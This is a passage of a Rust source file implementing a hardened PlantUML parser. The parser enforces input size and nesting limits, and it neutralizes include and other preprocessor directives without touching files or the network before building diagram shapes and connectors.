//! Hardened clean-room PlantUML (`.puml` / `.plantuml`) parser -> native
//! `officina_diagram::model::Diagram`.
//!
//! Enforces strict hostile-input ceilings before allocation (`MAX_PUML_BYTES`,
//! `MAX_PUML_LINES`, `MAX_LINE_BYTES`, `MAX_PUML_NODES`, `MAX_PUML_EDGES`,
//! `MAX_PACKAGE_DEPTH`, `MAX_LABEL_BYTES`), neutralizes all preprocessor
//! directives (`!include`, `!includeurl`, `!include_many`, `!pragma`, `!define`,
//! `!function`, `!procedure`, etc.) with `Report` `Kind::Inert` security notes
//! without ever touching files or network, builds native shapes, Visio
//! container packages, notes, and glued 1D connectors, and lays them out with
//! `officina_diagram::layout::auto_layout_ops` (Sugiyama TB / LR).

use std::collections::HashMap;
use std::fmt;

use officina_diagram::layout::{LayoutAlgorithm, LayoutDir};
use officina_diagram::model::*;

use crate::mermaid::read::{
    apply_layout_and_fit, build_node_shape, make_container_shape, make_glued_connector,
    normalize_label_breaks, parse_color_value, truncate_label, truncate_name, validate_text_input,
    NodeShapeKind,
};
use crate::report::{Kind, Report};

/// Maximum accepted raw PlantUML input size (4 MiB).
pub const MAX_PUML_BYTES: usize = 4 << 20;
/// Maximum accepted lines in one PlantUML file (including blanks/comments).
pub const MAX_PUML_LINES: usize = 50_000;
/// Maximum accepted length of a single line in bytes.
pub const MAX_LINE_BYTES: usize = 8_192;
/// Maximum nodes (including packages and notes) created.
pub const MAX_PUML_NODES: usize = 2_000;
/// Maximum edges / connectors created.
pub const MAX_PUML_EDGES: usize = 8_000;
/// Maximum nested `{ ... }` package/container depth.
pub const MAX_PACKAGE_DEPTH: usize = 16;
/// Maximum label byte length (UTF-8 char-boundary truncated).
pub const MAX_LABEL_BYTES: usize = 4_096;

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum PlantUmlError {
    InvalidUtf8,
    ControlChar,
    Limit(String),
    Syntax(String),
}

impl fmt::Display for PlantUmlError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            PlantUmlError::InvalidUtf8 => write!(f, "PlantUML input is not valid UTF-8"),
            PlantUmlError::ControlChar => {
                write!(f, "PlantUML input contains disallowed control characters")
            }
            PlantUmlError::Limit(m) => write!(f, "PlantUML limit exceeded: {m}"),
            PlantUmlError::Syntax(m) => write!(f, "PlantUML syntax error: {m}"),
        }
    }
}

impl std::error::Error for PlantUmlError {}

/// Import statistics and structured fidelity report returned alongside a read diagram.
#[derive(Debug, Default)]
pub struct Loaded {
    pub report: Report,
    pub pages: u64,
    pub shapes: u64,
    pub nodes: u64,
    pub edges: u64,
}

// ── Internal IR ──────────────────────────────────────────────────────────────

#[derive(Debug, Clone)]
struct PumlNode {
    id: String,
    label: String,
    shape: NodeShapeKind,
    fill: Option<Color>,
    stroke: Option<Color>,
    owner_pkg: Option<usize>,
    explicit_kind: bool,
}

#[derive(Debug, Clone)]
struct PumlPackage {
    id: String,
    title: String,
    depth: usize,
    fill: Option<Color>,
    members_nodes: Vec<String>,
    members_pkgs: Vec<usize>,
}

#[derive(Debug, Clone)]
struct PumlEdge {
    src: String,
    dst: String,
    label: String,
    dash: DashPattern,
    width_pt: f64,
    begin_arrow: u8,
    end_arrow: u8,
    stroke_color: Option<Color>,
}

struct PendingNote {
    id: String,
    target: Option<String>,
    lines: Vec<String>,
    bytes: usize,
    truncated: bool,
}

struct PendingClass {
    node_id: String,
    members: Vec<String>,
    bytes: usize,
    truncated: bool,
}

struct Parser<'a> {
    dir: LayoutDir,
    title: Option<String>,
    node_order: Vec<String>,
    nodes: HashMap<String, PumlNode>,
    edges: Vec<PumlEdge>,
    packages: Vec<PumlPackage>,
    pkg_aliases: HashMap<String, usize>,
    pkg_stack: Vec<usize>,
    note_counter: usize,
    pkg_counter: usize,
    saw_inert: bool,
    report: &'a mut Report,
}

impl<'a> Parser<'a> {
    fn new(report: &'a mut Report) -> Self {
        Self {
            dir: LayoutDir::TopToBottom,
            title: None,
            node_order: Vec::new(),
            nodes: HashMap::new(),
            edges: Vec::new(),
            packages: Vec::new(),
            pkg_aliases: HashMap::new(),
            pkg_stack: Vec::new(),
            note_counter: 0,
            pkg_counter: 0,
            saw_inert: false,
            report,
        }
    }

    fn total_entities(&self) -> usize {
        self.node_order.len().saturating_add(self.packages.len())
    }

    fn check_node_budget(&self) -> Result<(), PlantUmlError> {
        if self.total_entities() >= MAX_PUML_NODES {
            return Err(PlantUmlError::Limit(format!(
                "node/container count exceeds MAX_PUML_NODES ({MAX_PUML_NODES})"
            )));
        }
        Ok(())
    }

    fn push_edge(&mut self, edge: PumlEdge) -> Result<(), PlantUmlError> {
        if self.edges.len() >= MAX_PUML_EDGES {
            return Err(PlantUmlError::Limit(format!(
                "edge count exceeds MAX_PUML_EDGES ({MAX_PUML_EDGES})"
            )));
        }
        self.edges.push(edge);
        Ok(())
    }

    fn ensure_node(
        &mut self,
        raw_id: &str,
        raw_label: Option<&str>,
        shape_hint: Option<NodeShapeKind>,
        fill_hint: Option<Color>,
        stroke_hint: Option<Color>,
        explicit: bool,
    ) -> Result<String, PlantUmlError> {
        let id = truncate_name(raw_id.trim());
        if id.is_empty() {
            return Err(PlantUmlError::Syntax("empty PlantUML node identifier".into()));
        }
        let active_pkg = self.pkg_stack.last().copied();
        if let Some(existing) = self.nodes.get_mut(&id) {
            if let Some(lbl) = raw_label {
                let norm = truncate_label(&normalize_label_breaks(lbl), MAX_LABEL_BYTES, self.report);
                if !norm.is_empty() && (explicit || existing.label == existing.id) {
                    existing.label = norm;
                }
            }
            if let Some(sh) = shape_hint {
                if explicit || !existing.explicit_kind {
                    existing.shape = sh;
                    if explicit {
                        existing.explicit_kind = true;
                    }
                }
            }
            if let Some(fc) = fill_hint {
                if explicit || existing.fill.is_none() {
                    existing.fill = Some(fc);
                }
            }
            if let Some(sc) = stroke_hint {
                if explicit || existing.stroke.is_none() {
                    existing.stroke = Some(sc);
                }
            }
            if existing.owner_pkg.is_none() {
                if let Some(pi) = active_pkg {
                    existing.owner_pkg = Some(pi);
                    if let Some(pkg) = self.packages.get_mut(pi) {
                        pkg.members_nodes.push(id.clone());
                    }
                }
            }
            return Ok(id);
        }

        self.check_node_budget()?;
        let label = match raw_label {
            Some(l) if !l.is_empty() => {
                truncate_label(&normalize_label_breaks(l), MAX_LABEL_BYTES, self.report)
            }
            _ => truncate_label(&normalize_label_breaks(&id), MAX_LABEL_BYTES, self.report),
        };
        let node = PumlNode {
            id: id.clone(),
            label,
            shape: shape_hint.unwrap_or(NodeShapeKind::Rect),
            fill: fill_hint,
            stroke: stroke_hint,
            owner_pkg: active_pkg,
            explicit_kind: explicit && shape_hint.is_some(),
        };
        self.nodes.insert(id.clone(), node);
        self.node_order.push(id.clone());
        if let Some(pi) = active_pkg {
            if let Some(pkg) = self.packages.get_mut(pi) {
                pkg.members_nodes.push(id.clone());
            }
        }
        Ok(id)
    }

    fn open_package(
        &mut self,
        raw_id: &str,
        raw_title: &str,
        fill: Option<Color>,
    ) -> Result<usize, PlantUmlError> {
        if self.pkg_stack.len() >= MAX_PACKAGE_DEPTH {
            return Err(PlantUmlError::Limit(format!(
                "package nesting depth exceeds MAX_PACKAGE_DEPTH ({MAX_PACKAGE_DEPTH})"
            )));
        }
        self.check_node_budget()?;
        let idx = self.packages.len();
        let id = if raw_id.trim().is_empty() {
            self.pkg_counter += 1;
            format!("package_{}", self.pkg_counter)
        } else {
            truncate_name(raw_id.trim())
        };
        let title = if raw_title.trim().is_empty() {
            id.clone()
        } else {
            truncate_label(&normalize_label_breaks(raw_title.trim()), MAX_LABEL_BYTES, self.report)
        };
        let depth = self.pkg_stack.len();
        if let Some(&parent) = self.pkg_stack.last() {
            if let Some(p) = self.packages.get_mut(parent) {
                p.members_pkgs.push(idx);
            }
        }
        self.packages.push(PumlPackage {
            id: id.clone(),
            title,
            depth,
            fill,
            members_nodes: Vec::new(),
            members_pkgs: Vec::new(),
        });
        self.pkg_aliases.entry(id).or_insert(idx);
        self.pkg_stack.push(idx);
        Ok(idx)
    }

    fn add_note(
        &mut self,
        custom_alias: Option<&str>,
        target: Option<&str>,
        body: &str,
    ) -> Result<(), PlantUmlError> {
        let note_id = match custom_alias {
            Some(a) if !a.trim().is_empty() => truncate_name(a.trim()),
            _ => {
                self.note_counter += 1;
                format!("__note_{}", self.note_counter)
            }
        };
        let label = truncate_label(&normalize_label_breaks(body.trim()), MAX_LABEL_BYTES, self.report);
        let note_fill = Some(Color::rgb(0xFE, 0xF9, 0xC3));
        let note_stroke = Some(Color::rgb(0xCA, 0x8A, 0x04));
        let actual_id = self.ensure_node(
            &note_id,
            Some(&label),
            Some(NodeShapeKind::Rect),
            note_fill,
            note_stroke,
            true,
        )?;
        if let Some(tgt) = target {
            let tgt_clean = unquote_token(tgt.trim());
            if !tgt_clean.is_empty() {
                let tgt_key = truncate_name(&tgt_clean);
                let dst = if self.pkg_aliases.contains_key(&tgt_key) {
                    tgt_key
                } else {
                    self.ensure_node(&tgt_clean, None, None, None, None, false)?
                };
                self.push_edge(PumlEdge {
                    src: actual_id,
                    dst,
                    label: String::new(),
                    dash: DashPattern::Dot,
                    width_pt: 1.0,
                    begin_arrow: 0,
                    end_arrow: 0,
                    stroke_color: Some(Color::rgb(0xCA, 0x8A, 0x04)),
                })?;
            }
        }
        Ok(())
    }
}

// ── Public Entry Point ───────────────────────────────────────────────────────

/// Parses a PlantUML diagram (`.puml` / `.plantuml`) into a laid-out native [`Diagram`].
pub fn read(data: &[u8]) -> Result<(Diagram, Loaded), PlantUmlError> {
    let text = validate_text_input(data, MAX_PUML_BYTES).map_err(|kind| match kind {
        "limit" => PlantUmlError::Limit(format!(
            "input exceeds MAX_PUML_BYTES ({} MiB)",
            MAX_PUML_BYTES >> 20
        )),
        "utf8" => PlantUmlError::InvalidUtf8,
        _ => PlantUmlError::ControlChar,
    })?;

    let body = text.strip_prefix('\u{feff}').unwrap_or(text);

    // Pre-pass: strictly bound total line count and per-line byte length across the entire input,
    // and strip PlantUML block comments `/' ... '/` safely without byte-slicing mid-UTF-8.
    let mut raw_lines: Vec<String> = Vec::new();
    let mut in_block_comment = false;
    let mut line_count = 0usize;
    let mut has_startuml = false;

    for raw in body.split('\n') {
        line_count += 1;
        if line_count > MAX_PUML_LINES {
            return Err(PlantUmlError::Limit(format!(
                "line count exceeds MAX_PUML_LINES ({MAX_PUML_LINES})"
            )));
        }
        let line = raw.strip_suffix('\r').unwrap_or(raw);
        if line.len() > MAX_LINE_BYTES {
            return Err(PlantUmlError::Limit(format!(
                "line {line_count} exceeds MAX_LINE_BYTES ({MAX_LINE_BYTES})"
            )));
        }
        let cleaned = strip_block_comments_on_line(line, &mut in_block_comment);
        let trimmed = cleaned.trim();
        if starts_with_keyword_ci(trimmed, "@startuml").is_some() {
            has_startuml = true;
        }
        raw_lines.push(cleaned);
    }

    if in_block_comment {
        return Err(PlantUmlError::Syntax("unclosed block comment /'".into()));
    }

    let mut loaded = Loaded::default();
    let mut p = Parser::new(&mut loaded.report);

    let mut in_diagram = !has_startuml;
    let mut in_preproc_block = false;
    let mut in_style_tag = false;
    let mut skip_brace_depth = 0usize;
    let mut skip_end_kw: Option<&'static str> = None;
    let mut pending_note: Option<PendingNote> = None;
    let mut pending_class: Option<PendingClass> = None;
    let mut pending_title_lines: Option<Vec<String>> = None;

    for line_buf in &raw_lines {
        let trimmed = line_buf.trim();

        // Neutralize preprocessor directives (`!...`) everywhere — even outside `@startuml`.
        if let Some(directive) = leading_preproc_directive(trimmed) {
            if in_preproc_block {
                if matches!(
                    directive.as_str(),
                    "!endfunction" | "!endprocedure" | "!enddefinelong"
                ) {
                    in_preproc_block = false;
                }
                continue;
            }
            if is_preproc_block_start(trimmed, &directive) {
                in_preproc_block = true;
            }
            record_inert_directive(p.report, &directive);
            p.saw_inert = true;
            continue;
        }

        if in_preproc_block {
            continue;
        }

        // Handle `@startuml` / `@enduml` framing.
        if let Some(rest) = starts_with_keyword_ci(trimmed, "@startuml") {
            in_diagram = true;
            let t = rest.trim();
            if !t.is_empty() && p.title.is_none() {
                p.title = Some(truncate_name(t));
            }
            continue;
        }
        if starts_with_keyword_ci(trimmed, "@enduml").is_some() {
            if in_diagram {
                break;
            }
            continue;
        }
        if !in_diagram {
            continue;
        }

        // Multi-line `<style> ... </style>` block.
        if in_style_tag {
            if trimmed.to_ascii_lowercase().contains("</style>") {
                in_style_tag = false;
            }
            continue;
        }
        if trimmed.eq_ignore_ascii_case("<style>")
            || trimmed.to_ascii_lowercase().starts_with("<style>")
        {
            if !trimmed.to_ascii_lowercase().contains("</style>") {
                in_style_tag = true;
            }
            continue;
        }

        // Multi-line skipped blocks (legend, header, footer).
        if let Some(end_kw) = skip_end_kw {
            let lower = trimmed.to_ascii_lowercase();
            let compact = lower.replace(' ', "");
            if compact == end_kw {
                skip_end_kw = None;
            }
            continue;
        }

        // Multi-line `title ... end title`.
        if let Some(ref mut tlines) = pending_title_lines {
            let lower = trimmed.to_ascii_lowercase();
            if lower == "end title" || lower == "endtitle" {
                let joined = tlines.join(" ");
                if !joined.trim().is_empty() {
                    p.title = Some(truncate_name(joined.trim()));
                }
                pending_title_lines = None;
            } else if !trimmed.is_empty() && tlines.len() < 8 {
                tlines.push(trimmed.to_string());
            }
            continue;
        }

        // Multi-line `note ... end note`.
        if let Some(mut note) = pending_note.take() {
            let lower = trimmed.to_ascii_lowercase();
            if lower == "end note" || lower == "endnote" {
                if note.truncated {
                    p.report.note(Kind::Dropped, "oversized PlantUML note truncated to 4 KiB");
                }
                let body_text = note.lines.join("\n");
                let alias_opt = (!note.id.is_empty()).then_some(note.id.as_str());
                p.add_note(alias_opt, note.target.as_deref(), &body_text)?;
            } else {
                if note.bytes < MAX_LABEL_BYTES {
                    let rem = MAX_LABEL_BYTES.saturating_sub(note.bytes);
                    let piece = truncate_utf8_bytes(trimmed, rem);
                    if piece.len() < trimmed.len() {
                        note.truncated = true;
                    }
                    note.bytes = note.bytes.saturating_add(piece.len().saturating_add(1));
                    note.lines.push(piece.to_string());
                } else {
                    note.truncated = true;
                }
                pending_note = Some(note);
            }
            continue;
        }

        // Multi-line `class Foo { ... }` member body.
        if let Some(mut cls) = pending_class.take() {
            if trimmed == "}" {
                if cls.truncated {
                    p.report.note(Kind::Dropped, "oversized PlantUML class body truncated to 4 KiB");
                }
                if !cls.members.is_empty() {
                    if let Some(node) = p.nodes.get_mut(&cls.node_id) {
                        let mut combined = node.label.clone();
                        combined.push_str("\n---\n");
                        combined.push_str(&cls.members.join("\n"));
                        node.label = truncate_label(&combined, MAX_LABEL_BYTES, p.report);
                    }
                }
            } else {
                if trimmed.ends_with('{') {
                    return Err(PlantUmlError::Limit(
                        "unexpected nested '{' inside class body".into(),
                    ));
                }
                if !trimmed.is_empty() && !trimmed.starts_with('\'') {
                    if cls.bytes < MAX_LABEL_BYTES {
                        let rem = MAX_LABEL_BYTES.saturating_sub(cls.bytes);
                        let piece = truncate_utf8_bytes(trimmed, rem);
                        if piece.len() < trimmed.len() {
                            cls.truncated = true;
                        }
                        cls.bytes = cls.bytes.saturating_add(piece.len().saturating_add(1));
                        cls.members.push(piece.to_string());
                    } else {
                        cls.truncated = true;
                    }
                }
                pending_class = Some(cls);
            }
            continue;
        }

        // Skipped `skinparam ... { ... }` block (still depth-bounded!).
        if skip_brace_depth > 0 {
            if trimmed.ends_with('{') {
                skip_brace_depth += 1;
                if skip_brace_depth > MAX_PACKAGE_DEPTH {
                    return Err(PlantUmlError::Limit(format!(
                        "block nesting depth exceeds MAX_PACKAGE_DEPTH ({MAX_PACKAGE_DEPTH})"
                    )));
                }
            }
            if trimmed == "}" || trimmed.starts_with('}') {
                skip_brace_depth = skip_brace_depth.saturating_sub(1);
            }
            continue;
        }

        // Empty line or single-line PlantUML comment `' ...`.
        if trimmed.is_empty() || trimmed.starts_with('\'') {
            continue;
        }

        // Closing brace of a package/container.
        if trimmed == "}" {
            if p.pkg_stack.pop().is_none() {
                return Err(PlantUmlError::Syntax("unmatched '}'".into()));
            }
            continue;
        }

        // Direction directives.
        if trimmed.eq_ignore_ascii_case("left to right direction") {
            p.dir = LayoutDir::LeftToRight;
            continue;
        }
        if trimmed.eq_ignore_ascii_case("top to bottom direction") {
            p.dir = LayoutDir::TopToBottom;
            continue;
        }

        // Title directive.
        if let Some(rest) = starts_with_keyword_ci(trimmed, "title") {
            let t = rest.trim();
            if t.is_empty() {
                pending_title_lines = Some(Vec::new());
            } else {
                p.title = Some(truncate_name(unquote_token(t).as_str()));
            }
            continue;
        }

        // Benign visual/sequence directives to skip gracefully.
        if let Some(rest) = starts_with_keyword_ci(trimmed, "skinparam") {
            if rest.trim_end().ends_with('{') {
                skip_brace_depth = 1;
            }
            continue;
        }
        if starts_with_keyword_ci(trimmed, "legend").is_some() {
            skip_end_kw = Some("endlegend");
            continue;
        }
        if starts_with_keyword_ci(trimmed, "header").is_some() && trimmed.eq_ignore_ascii_case("header") {
            skip_end_kw = Some("endheader");
            continue;
        }
        if starts_with_keyword_ci(trimmed, "footer").is_some() && trimmed.eq_ignore_ascii_case("footer") {
            skip_end_kw = Some("endfooter");
            continue;
        }
        if is_benign_skip_line(trimmed) {
            continue;
        }

        // Notes: `note left/right/top/bottom of X [: text]`, `note over X [: text]`, `note "text" as N`.
        if let Some(rest) = starts_with_keyword_ci(trimmed, "note") {
            if let Some(ml) = parse_note_line(&mut p, rest)? {
                pending_note = Some(ml);
            }
            continue;
        }

        // Connectors (check before shorthand `[A]` / `(A)` declarations so `[A] --> [B]` parses as connector).
        if parse_connector_line(&mut p, trimmed)? {
            continue;
        }

        // Keyword element / container / class declarations.
        if let Some(maybe_cls) = parse_keyword_declaration(&mut p, trimmed)? {
            pending_class = maybe_cls;
            continue;
        }

        // Standalone shorthand elements: `[Component] [as Alias]`, `(Usecase) [as Alias]`, `:Actor: [as Alias]`.
        if parse_shorthand_declaration(&mut p, trimmed)? {
            continue;
        }

        // Unrecognized bare `{` bomb protection: count against package depth.
        if trimmed == "{" || trimmed.ends_with('{') {
            p.open_package("", "", None)?;
            continue;
        }
    }

    if pending_note.is_some() {
        return Err(PlantUmlError::Syntax("unclosed multi-line 'note' block".into()));
    }
    if pending_class.is_some() {
        return Err(PlantUmlError::Syntax("unclosed class '{' block".into()));
    }
    if skip_brace_depth > 0 || !p.pkg_stack.is_empty() {
        return Err(PlantUmlError::Syntax("unclosed '{' block".into()));
    }

    if !has_startuml && p.node_order.is_empty() && p.packages.is_empty() && !p.saw_inert {
        return Err(PlantUmlError::Syntax(
            "empty or unrecognized PlantUML diagram".into(),
        ));
    }

    // ── Materialize into native `officina_diagram::model::Diagram` ──────────
    let dir = p.dir;
    let title = p.title.unwrap_or_else(|| "PlantUML Diagram".into());
    let node_order = p.node_order;
    let nodes = p.nodes;
    let edges = p.edges;
    let packages = p.packages;
    let pkg_aliases = p.pkg_aliases;

    let mut doc = Diagram::new();
    doc.title = truncate_name(&title);
    let mut page = Page::new(1, "Diagram");
    doc.next_id = 2;

    let mut pkg_sids: Vec<ShapeId> = Vec::with_capacity(packages.len());
    for _ in 0..packages.len() {
        pkg_sids.push(doc.alloc_id());
    }
    let mut node_sids: HashMap<String, ShapeId> = HashMap::with_capacity(node_order.len());
    for nid in &node_order {
        node_sids.insert(nid.clone(), doc.alloc_id());
    }

    // Add package containers FIRST in top_level (outer-before-inner) so they render behind members.
    for (pi, pkg) in packages.iter().enumerate() {
        let sid = pkg_sids[pi];
        let mut members: Vec<ShapeId> = Vec::new();
        for &child_pi in &pkg.members_pkgs {
            if let Some(&cid) = pkg_sids.get(child_pi) {
                members.push(cid);
            }
        }
        for nid in &pkg.members_nodes {
            if let Some(&cid) = node_sids.get(nid) {
                members.push(cid);
            }
        }
        let fill_ov = pkg.fill.map(Fill::Solid);
        let container = make_container_shape(
            sid,
            &pkg.id,
            &pkg.title,
            pkg.depth,
            members,
            fill_ov,
            None,
            None,
        );
        page.add_shape(container);
    }

    // Add node shapes.
    for nid in &node_order {
        let Some(node) = nodes.get(nid) else { continue };
        let Some(&sid) = node_sids.get(nid) else { continue };
        let fill_ov = node.fill.map(Fill::Solid);
        let stroke_ov = node.stroke.map(|c| Stroke {
            color: Some(c),
            width_pt: 1.0,
            ..Default::default()
        });
        let shape = build_node_shape(sid, &node.id, &node.label, node.shape, fill_ov, stroke_ov, None);
        page.add_shape(shape);
    }

    // Add glued 1D connectors.
    for e in &edges {
        let src_id = node_sids
            .get(&e.src)
            .copied()
            .or_else(|| pkg_aliases.get(&e.src).and_then(|&pi| pkg_sids.get(pi).copied()));
        let dst_id = node_sids
            .get(&e.dst)
            .copied()
            .or_else(|| pkg_aliases.get(&e.dst).and_then(|&pi| pkg_sids.get(pi).copied()));
        let (Some(src_id), Some(dst_id)) = (src_id, dst_id) else {
            continue;
        };
        let cid = doc.alloc_id();
        let (conn, cb, ce) = make_glued_connector(
            cid,
            src_id,
            dst_id,
            &e.label,
            e.dash.clone(),
            e.width_pt,
            e.begin_arrow,
            e.end_arrow,
            e.stroke_color,
            None,
        );
        page.add_shape(conn);
        page.connects.push(cb);
        page.connects.push(ce);
    }

    loaded.nodes = node_order.len() as u64;
    loaded.edges = edges.len() as u64;
    doc.pages = vec![page];

    if !doc.pages[0].shapes.is_empty() {
        apply_layout_and_fit(&mut doc, LayoutAlgorithm::Hierarchical(dir));
    }

    loaded.pages = doc.pages.len() as u64;
    loaded.shapes = doc.pages.iter().map(|pg| pg.shapes.len() as u64).sum();
    Ok((doc, loaded))
}

// ── UTF-8 Safe Lexical & Preprocessor Helpers ────────────────────────────────

/// Returns a prefix of `s` of at most `max_bytes` bytes, always aligned on a UTF-8 char boundary.
fn truncate_utf8_bytes(s: &str, max_bytes: usize) -> &str {
    if s.len() <= max_bytes {
        return s;
    }
    let mut end = max_bytes;
    while end > 0 && !s.is_char_boundary(end) {
        end -= 1;
    }
    &s[..end]
}

/// Strips PlantUML block comments `/' ... '/` from a single line, tracking cross-line comment state
/// and ignoring `/'` inside double-quoted strings. Always advances on UTF-8 char boundaries.
fn strip_block_comments_on_line(line: &str, in_comment: &mut bool) -> String {
    let mut out = String::with_capacity(line.len());
    let mut in_quote = false;
    let mut iter = line.char_indices().peekable();
    while let Some((idx, ch)) = iter.next() {
        if *in_comment {
            if ch == '\'' {
                if let Some(&(_, '/')) = iter.peek() {
                    let _ = iter.next();
                    *in_comment = false;
                }
            }
            continue;
        }
        if ch == '\\' && in_quote {
            out.push(ch);
            if let Some((_, next_ch)) = iter.next() {
                out.push(next_ch);
            }
            continue;
        }
        if ch == '"' {
            in_quote = !in_quote;
            out.push(ch);
            continue;
        }
        if !in_quote && ch == '/' {
            if let Some(&(_, '\'')) = iter.peek() {
                let _ = iter.next();
                *in_comment = true;
                continue;
            }
        }
        // Keep exact char.
        let _ = idx;
        out.push(ch);
    }
    out
}

/// If `trimmed` starts with an ASCII keyword (case-insensitive) followed by whitespace or end-of-line,
/// returns the remainder after the keyword.
fn starts_with_keyword_ci<'a>(trimmed: &'a str, kw: &str) -> Option<&'a str> {
    if trimmed.len() < kw.len() || !trimmed.is_char_boundary(kw.len()) {
        return None;
    }
    let head = &trimmed[..kw.len()];
    if !head.eq_ignore_ascii_case(kw) {
        return None;
    }
    let rest = &trimmed[kw.len()..];
    if rest.is_empty() {
        Some("")
    } else if rest.starts_with(char::is_whitespace) {
        Some(rest.trim_start())
    } else {
        None
    }
}

/// Detects a leading PlantUML preprocessor line (`!...`), neutralizing every line starting
/// with `!` and extracting only an ASCII `[A-Za-z0-9_]` directive keyword (never paths, URLs,
/// variable names, or values) so no untrusted payload can leak into the fidelity report.
fn leading_preproc_directive(trimmed: &str) -> Option<String> {
    let after_bang = trimmed.strip_prefix('!')?.trim_start();
    if after_bang.starts_with('$') {
        return Some("!var".to_string());
    }
    let kw_len = after_bang
        .bytes()
        .take(32)
        .take_while(|b| b.is_ascii_alphanumeric() || *b == b'_')
        .count();
    if kw_len == 0 {
        return Some("!".to_string());
    }
    // All `kw_len` bytes are ASCII, so `&after_bang[..kw_len]` is a valid char boundary.
    let mut out = String::with_capacity(kw_len + 1);
    out.push('!');
    out.push_str(&after_bang[..kw_len].to_ascii_lowercase());
    Some(out)
}

fn is_preproc_block_start(trimmed: &str, directive: &str) -> bool {
    if matches!(directive, "!function" | "!procedure" | "!definelong") {
        return true;
    }
    if directive == "!unquoted" {
        let after_bang = trimmed.strip_prefix('!').unwrap_or("").trim_start();
        if let Some(rest) = starts_with_keyword_ci(after_bang, "unquoted") {
            return starts_with_keyword_ci(rest, "function").is_some()
                || starts_with_keyword_ci(rest, "procedure").is_some();
        }
    }
    false
}

fn record_inert_directive(report: &mut Report, directive: &str) {
    match directive {
        "!include" | "!includeurl" | "!include_many" | "!include_once" | "!includesub" => {
            report.note_at(
                Kind::Inert,
                "PlantUML include directive neutralized (external files and URLs are never read)",
                || directive.to_string(),
            );
        }
        _ => {
            report.note_at(
                Kind::Inert,
                "PlantUML preprocessor directive neutralized",
                || directive.to_string(),
            );
        }
    }
}

fn is_benign_skip_line(trimmed: &str) -> bool {
    if trimmed.starts_with("==") && trimmed.ends_with("==") && trimmed.len() >= 4 {
        return true;
    }
    if trimmed == "..." || trimmed == "|||" || trimmed == "---" {
        return true;
    }
    if find_arrow_span(trimmed).is_some() {
        return false;
    }
    for kw in [
        "hide",
        "show",
        "scale",
        "autonumber",
        "newpage",
        "caption",
        "header",
        "footer",
        "activate",
        "deactivate",
        "destroy",
        "create",
        "return",
        "alt",
        "else",
        "opt",
        "loop",
        "par",
        "break",
        "critical",
        "group",
        "box",
        "end",
        "allow_mixing",
        "allowmixing",
        "together",
        "pragma",
        "set",
        "remove",
        "restore",
        "sprite",
    ] {
        if let Some(rest) = starts_with_keyword_ci(trimmed, kw) {
            // `together {` is handled as a container, not skipped.
            if kw == "together" && rest.trim_end().ends_with('{') {
                return false;
            }
            return true;
        }
    }
    false
}

fn unquote_token(s: &str) -> String {
    let t = s.trim();
    if t.len() >= 2 && t.starts_with('"') && t.ends_with('"') {
        let inner = &t[1..t.len() - 1];
        unescape_quoted(inner)
    } else {
        t.to_string()
    }
}

fn unescape_quoted(inner: &str) -> String {
    let mut out = String::with_capacity(inner.len());
    let mut chars = inner.chars();
    while let Some(c) = chars.next() {
        if c == '\\' {
            match chars.next() {
                Some('n') => out.push('\n'),
                Some('t') => out.push('\t'),
                Some('"') => out.push('"'),
                Some('\\') => out.push('\\'),
                Some(other) => {
                    out.push('\\');
                    out.push(other);
                }
                None => out.push('\\'),
            }
        } else {
            out.push(c);
        }
    }
    out
}

// ── Note Parsing ─────────────────────────────────────────────────────────────

fn parse_note_line(p: &mut Parser<'_>, rest: &str) -> Result<Option<PendingNote>, PlantUmlError> {
    let rest = rest.trim();
    if rest.is_empty() {
        return Ok(None);
    }

    // Form: `note "floating text" as N1`
    if rest.starts_with('"') {
        let toks = tokenize_decl(rest);
        if let Some(DeclTok::Quoted(body)) = toks.first() {
            let mut alias = None;
            let mut i = 1usize;
            while i < toks.len() {
                if matches!(&toks[i], DeclTok::Word(w) if w.eq_ignore_ascii_case("as")) {
                    if let Some(DeclTok::Word(a)) = toks.get(i + 1) {
                        alias = Some(a.as_str());
                    }
                    break;
                }
                i += 1;
            }
            p.add_note(alias, None, body)?;
            return Ok(None);
        }
    }

    // Form: `note as N1` (multi-line floating note)
    if let Some(after_as) = starts_with_keyword_ci(rest, "as") {
        let alias = after_as.split_whitespace().next().unwrap_or("");
        return Ok(Some(PendingNote {
            id: alias.to_string(),
            target: None,
            lines: Vec::new(),
            bytes: 0,
            truncated: false,
        }));
    }

    // Forms: `note (left|right|top|bottom) [of TARGET] [: text]` or `note over TARGET [: text]`
    let after_pos = starts_with_keyword_ci(rest, "left")
        .or_else(|| starts_with_keyword_ci(rest, "right"))
        .or_else(|| starts_with_keyword_ci(rest, "top"))
        .or_else(|| starts_with_keyword_ci(rest, "bottom"))
        .or_else(|| starts_with_keyword_ci(rest, "over"))
        .unwrap_or(rest);

    let after_of = starts_with_keyword_ci(after_pos, "of").unwrap_or(after_pos);

    if let Some((lhs, rhs)) = split_first_colon_outside_quotes(after_of) {
        let target = extract_note_target(lhs);
        p.add_note(None, target.as_deref(), rhs.trim())?;
        return Ok(None);
    }

    let target = extract_note_target(after_of);
    Ok(Some(PendingNote {
        id: String::new(),
        target,
        lines: Vec::new(),
        bytes: 0,
        truncated: false,
    }))
}

fn extract_note_target(s: &str) -> Option<String> {
    let s = s.trim();
    if s.is_empty() {
        return None;
    }
    // `note over A, B` -> attach to first target `A`.
    let first = s.split(',').next().unwrap_or(s).trim();
    if first.is_empty() {
        return None;
    }
    let toks = tokenize_decl(first);
    match toks.first() {
        Some(DeclTok::Quoted(q))
        | Some(DeclTok::Bracket(q))
        | Some(DeclTok::Paren(q))
        | Some(DeclTok::Word(q)) => Some(q.clone()),
        _ => None,
    }
}

fn split_first_colon_outside_quotes(s: &str) -> Option<(&str, &str)> {
    let mut in_quote = false;
    let mut depth_sq = 0usize;
    let mut depth_par = 0usize;
    let mut escaped = false;
    for (idx, ch) in s.char_indices() {
        if escaped {
            escaped = false;
            continue;
        }
        if ch == '\\' && in_quote {
            escaped = true;
            continue;
        }
        match ch {
            '"' => in_quote = !in_quote,
            '[' if !in_quote => depth_sq += 1,
            ']' if !in_quote => depth_sq = depth_sq.saturating_sub(1),
            '(' if !in_quote => depth_par += 1,
            ')' if !in_quote => depth_par = depth_par.saturating_sub(1),
            ':' if !in_quote && depth_sq == 0 && depth_par == 0 => {
                // `idx` and `idx + 1` are char boundaries because `:` is 1-byte ASCII.
                return Some((&s[..idx], &s[idx + 1..]));
            }
            _ => {}
        }
    }
    None
}

